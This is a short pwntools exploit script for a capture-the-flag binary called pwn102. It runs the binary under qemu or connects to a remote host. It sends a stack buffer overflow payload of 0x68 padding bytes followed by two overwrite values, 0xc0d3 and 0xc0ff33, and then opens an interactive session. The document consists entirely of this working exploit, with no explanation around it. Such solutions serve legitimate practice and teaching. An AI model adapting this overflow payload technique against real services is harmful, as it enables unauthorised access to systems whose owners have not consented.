from pwn import *

context.binary =ELF('./pwn102.pwn102')

# This host is aarch64, the binary is x86-64, so run it under qemu for offline testing.
QEMU = ['qemu-x86_64', '-L', '/usr/x86_64-linux-gnu']

def start():
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    return process(QEMU + [context.binary.path])

payload = b"A" * 0x68 + p32(0xc0d3) + p32(0xc0ff33)
io = start()
io.recv()
io.sendline(payload)
io.interactive()
